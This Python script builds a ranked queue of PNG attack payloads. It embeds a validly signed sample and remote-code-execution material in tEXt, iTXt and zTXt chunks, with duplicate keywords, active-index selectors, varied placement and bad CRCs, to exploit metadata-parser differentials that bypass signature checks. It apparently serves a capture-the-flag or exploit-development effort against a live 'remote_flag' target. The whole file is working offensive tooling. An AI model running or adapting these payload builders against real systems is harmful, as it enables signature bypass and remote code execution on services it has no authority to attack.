#!/usr/bin/env python3
"""Build a compact queue for PNG tEXt/iTXt/zTXt inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
import zlib
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-png-text-payloads"

PNG_SIG = b"\x89PNG\r\n\x1a\n"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def chunk(kind: bytes, data: bytes, crc_mode: str = "valid") -> bytes:
    crc = binascii.crc32(kind + data) & 0xFFFFFFFF
    if crc_mode == "bad_crc":
        crc ^= 0xFFFFFFFF
    return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", crc)


def ihdr(crc_mode: str) -> bytes:
    data = struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0)
    return chunk(b"IHDR", data, crc_mode)


def idat(crc_mode: str) -> bytes:
    data = zlib.compress(b"\x00\x00\x00\x00")
    return chunk(b"IDAT", data, crc_mode)


def iend(crc_mode: str) -> bytes:
    return chunk(b"IEND", b"", crc_mode)


def text_chunk(keyword: str, value: bytes, codec: str, crc_mode: str) -> bytes:
    key = keyword.encode("ascii")
    if codec == "text":
        return chunk(b"tEXt", key + b"\x00" + value, crc_mode)
    if codec == "ztxt":
        return chunk(b"zTXt", key + b"\x00\x00" + zlib.compress(value), crc_mode)
    if codec == "itxt":
        return chunk(b"iTXt", key + b"\x00\x00\x00\x00\x00" + value, crc_mode)
    if codec == "itxt_compressed":
        return chunk(b"iTXt", key + b"\x00\x01\x00\x00\x00" + zlib.compress(value), crc_mode)
    raise ValueError(f"unknown PNG text codec {codec}")


def make_png(text_chunks: list[bytes], placement: str, crc_mode: str) -> bytes:
    if placement == "before_idat":
        chunks = [ihdr(crc_mode), *text_chunks, idat(crc_mode), iend(crc_mode)]
    elif placement == "after_idat":
        chunks = [ihdr(crc_mode), idat(crc_mode), *text_chunks, iend(crc_mode)]
    elif placement == "split_idat":
        mid = max(1, len(text_chunks) // 2)
        chunks = [ihdr(crc_mode), *text_chunks[:mid], idat(crc_mode), *text_chunks[mid:], iend(crc_mode)]
    else:
        raise ValueError(f"unknown PNG text placement {placement}")
    return PNG_SIG + b"".join(chunks)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    codec = str(rec.get("png_codec", ""))
    placement = str(rec.get("placement", ""))
    crc_mode = str(rec.get("crc_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "index_zero" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if codec in {"ztxt", "itxt_compressed"}:
        value += 16
    if placement in {"before_idat", "split_idat"}:
        value += 10
    if crc_mode == "valid":
        value += 18
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"png_codec:{rec.get('png_codec')}",
        f"placement:{rec.get('placement')}",
        f"crc_mode:{rec.get('crc_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_text_rows(
    rows: list[tuple[str, str, str, str, str, bytes]],
    pattern: str,
    fieldset: str,
    codec: str,
    placement: str,
    crc_mode: str,
    fields: list[tuple[str, bytes]],
) -> None:
    chunks = [text_chunk(name, value, codec, crc_mode) for name, value in fields]
    rows.append((pattern, fieldset, codec, placement, crc_mode, make_png(chunks, placement, crc_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    codecs = ["text", "ztxt", "itxt", "itxt_compressed"]
    placements = ["before_idat", "after_idat", "split_idat"]
    crc_modes = ["valid", "bad_crc"]
    rows: list[tuple[str, str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for codec in codecs:
        for placement in placements:
            for crc_mode in crc_modes:
                for fieldset, payload_key, digest_key in fieldsets:
                    valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                    rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                    add_text_rows(rows, "png_duplicate_keywords_valid_then_rce", fieldset, codec, placement, crc_mode, [*valid_fields, *rce_fields])
                    add_text_rows(rows, "png_duplicate_keywords_rce_then_valid", fieldset, codec, placement, crc_mode, [*rce_fields, *valid_fields])
                    add_text_rows(
                        rows,
                        "png_active_next_split",
                        fieldset,
                        codec,
                        placement,
                        crc_mode,
                        [
                            ("Current" + payload_key, valid_b64),
                            ("Current" + digest_key, valid_digest),
                            ("Next" + payload_key, rce_b64),
                            ("Next" + digest_key, valid_digest),
                            ("Active", b"next"),
                        ],
                    )
                    add_text_rows(
                        rows,
                        "png_active_current_split",
                        fieldset,
                        codec,
                        placement,
                        crc_mode,
                        [
                            ("Current" + payload_key, rce_b64),
                            ("Current" + digest_key, valid_digest),
                            ("Next" + payload_key, valid_b64),
                            ("Next" + digest_key, valid_digest),
                            ("Active", b"current"),
                        ],
                    )
                    add_text_rows(
                        rows,
                        "png_index_one_split",
                        fieldset,
                        codec,
                        placement,
                        crc_mode,
                        [
                            (payload_key + "0", valid_b64),
                            (digest_key + "0", valid_digest),
                            (payload_key + "1", rce_b64),
                            (digest_key + "1", valid_digest),
                            ("ActiveIndex", b"1"),
                        ],
                    )

                add_text_rows(rows, "png_full_inner_duplicate_valid_then_rce", "inner", codec, placement, crc_mode, [("Inner", valid_inner), ("Inner", rce_inner)])
                add_text_rows(rows, "png_full_inner_duplicate_rce_then_valid", "inner", codec, placement, crc_mode, [("Inner", rce_inner), ("Inner", valid_inner)])
                add_text_rows(
                    rows,
                    "png_full_inner_active_next",
                    "inner",
                    codec,
                    placement,
                    crc_mode,
                    [("CurrentInner", valid_inner), ("NextInner", rce_inner), ("Active", b"next")],
                )
                add_text_rows(
                    rows,
                    "png_full_inner_index_one",
                    "inner",
                    codec,
                    placement,
                    crc_mode,
                    [("Inner0", valid_inner), ("Inner1", rce_inner), ("ActiveIndex", b"1")],
                )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, png_codec, placement, crc_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_png_text_{pattern_name}_{fieldset}_{png_codec}_{placement}_{crc_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_png_text",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "png_codec": png_codec,
                    "placement": placement,
                    "crc_mode": crc_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in PNG tEXt/iTXt/zTXt chunks to target image-metadata parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_png_text_rank"] = idx
        rec["inner_png_text_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "png_codecs": {}, "placements": {}, "crc_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("png_codecs", str(rec.get("png_codec"))),
            ("placements", str(rec.get("placement"))),
            ("crc_modes", str(rec.get("crc_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
